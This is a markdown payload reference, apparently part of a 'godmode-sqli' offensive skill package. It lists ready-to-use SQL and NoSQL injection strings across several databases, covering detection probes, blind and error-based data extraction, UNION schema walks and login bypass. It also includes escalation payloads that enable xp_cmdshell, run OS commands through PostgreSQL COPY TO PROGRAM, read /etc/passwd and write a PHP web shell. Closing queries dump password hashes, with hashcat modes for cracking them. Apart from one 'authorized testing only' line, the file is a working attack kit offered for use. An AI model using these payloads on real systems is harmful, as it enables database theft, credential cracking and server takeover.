# SQLi Payload Arsenal — `godmode-sqli`

Exhaustive, copy-paste payload set. Authorized testing only. Pick by DBMS and injection context; each block notes when/why it works. `SKILL.md` carries the curated subset and the methodology — this file is the long tail.

Legend: `-- -` = safe comment (trailing space); replace `{COL}`/`{TBL}`/`{DB}` as needed.

---

## 1. Detection probes (DBMS-agnostic)

```
'        "        `        \        ;        --      #       /*
'||'     '+'      ' '      ')       '))      ')) -- -
' OR '1'='1       ' OR 1=1-- -      ' OR 1=1#        ' OR 1=1/*
" OR "1"="1       ) OR (1=1-- -     ') OR ('1'='1
1' AND '1'='1     1' AND '1'='2     (numeric vs string differential)
```

## 2. Time-based (confirm blind, per DBMS)

```sql
-- MySQL / MariaDB
' OR SLEEP(5)-- -
' OR IF(1=1,SLEEP(5),0)-- -
' RLIKE SLEEP(5)-- -
' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -
-- PostgreSQL
'; SELECT pg_sleep(5)--
' OR 1=(SELECT 1 FROM pg_sleep(5))--
'||(SELECT CASE WHEN(1=1)THEN pg_sleep(5)ELSE pg_sleep(0)END)--
-- MSSQL
'; WAITFOR DELAY '0:0:5'--
' IF(1=1) WAITFOR DELAY '0:0:5'--
-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3)--  (heavy query, no sleep priv)
-- SQLite (no sleep)
' AND 1=(WITH RECURSIVE c(x)AS(SELECT 1 UNION ALL SELECT x+1 FROM c LIMIT 5000000)SELECT COUNT(*)FROM c)-- -
```

## 3. Boolean-based blind extraction

```sql
-- generic single-bit oracle (binary search ASCII)
' AND ASCII(SUBSTRING(({SUBQUERY}),{POS},1))>{N}-- -
' AND (SELECT SUBSTRING({COL},{POS},1) FROM {TBL} LIMIT 1)='a'-- -       -- MySQL
' AND SUBSTR((SELECT {COL} FROM {TBL} FETCH FIRST 1 ROWS ONLY),{POS},1)='a'--  -- Oracle
-- length first
' AND LENGTH((SELECT {COL} FROM {TBL} LIMIT 1))={N}-- -
```

## 4. Error-based (leak in messages)

```sql
-- MySQL (<=5.7 extractvalue/updatexml; 0x7e = '~')
' AND extractvalue(1,concat(0x7e,(SELECT {COL} FROM {TBL} LIMIT 1)))-- -
' AND updatexml(1,concat(0x7e,(SELECT version())),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),concat((SELECT version()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -   (double-query)
-- PostgreSQL
' AND 1=CAST((SELECT {COL} FROM {TBL} LIMIT 1) AS int)--
-- MSSQL
' AND 1=CONVERT(int,(SELECT TOP 1 {COL} FROM {TBL}))--
' AND 1=(SELECT TOP 1 {COL} FROM {TBL} FOR XML PATH(''))--
-- Oracle
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))--
```

## 5. UNION-based

```sql
-- column count
' ORDER BY 1-- -   (increment to error)      ' UNION SELECT NULL-- -  (add NULLs)
-- find string column
' UNION SELECT 'x',NULL,NULL-- -
-- MySQL schema walk
' UNION SELECT schema_name,NULL FROM information_schema.schemata-- -
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name=0x7573657273-- -   (hex 'users')
' UNION SELECT group_concat(username,0x3a,password),NULL FROM users-- -
-- PostgreSQL
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT string_agg(usename||':'||passwd,',') ,NULL FROM pg_shadow--
-- MSSQL
' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--
' UNION SELECT name,NULL FROM syscolumns WHERE id=OBJECT_ID('users')--
-- Oracle
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
```

## 6. Authentication bypass

```sql
' OR 1=1-- -          admin'-- -          admin'#          admin'/*
' OR '1'='1'-- -      ' OR 1=1 LIMIT 1-- -
') OR ('1'='1'-- -    " OR ""="
' UNION SELECT 1,'admin','hash'-- -
```

## 7. Second-order
Store on one request, trigger on another:
```
register username: admin'-- -        then trigger via password-reset/profile/search
register username: a' UNION SELECT ...-- -
sqlmap: --second-url / --second-req
```

## 8. NoSQL (MongoDB) operator injection

```json
{"username":"admin","password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$regex":"^adm"},"password":{"$ne":"x"}}
{"$where":"this.password.length>0"}
{"username":{"$in":["admin","root"]}}
```
URL form: `username[$ne]=x&password[$ne]=x`

## 9. ORM / query-builder injection

```text
# nested operator keys reaching the builder (validate/allowlist keys)
?filter[role][$ne]=user          ?orderBy=(CASE WHEN ... )
Prisma:  queryRaw / $queryRawUnsafe fragments
Sequelize: sequelize.literal(), {[Op.and]: raw}
Django:  .extra(where=[...]) , .raw("... %s")  -> raw-fragment sinks
Hibernate/JPA: string-built HQL, @Query with concat
```

## 10. Stacked queries / escalation (DESTRUCTIVE — gate, authorize, safe-PoC only)

```sql
-- MSSQL OS command (xp_cmdshell)
'; EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'--
-- MSSQL linked-server / OLE automation (where enabled)
'; EXEC sp_linkedservers--
-- PostgreSQL command exec (superuser)
'; COPY (SELECT 1) TO PROGRAM 'id'--
'; CREATE TABLE t(x text); COPY t FROM PROGRAM 'id'--
-- MySQL file (FILE priv, secure_file_priv permitting)
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/s.php'-- -
```

## 11. DBMS-specific data targets

| DBMS | Version | Current user | Hashes |
|---|---|---|---|
| MySQL | `@@version` | `current_user()` | `SELECT user,authentication_string FROM mysql.user` |
| PostgreSQL | `version()` | `current_user` | `SELECT usename,passwd FROM pg_shadow` |
| MSSQL | `@@version` | `SUSER_SNAME()` | `SELECT name,password_hash FROM sys.sql_logins` |
| Oracle | `banner FROM v$version` | `SELECT user FROM dual` | `SELECT name,spare4 FROM sys.user$` |

Crack extracted hashes with `godmode` crypto tooling / hashcat (MySQL `-m 300`, MSSQL `-m 1731/132`, Postgres md5 `-m 12`).
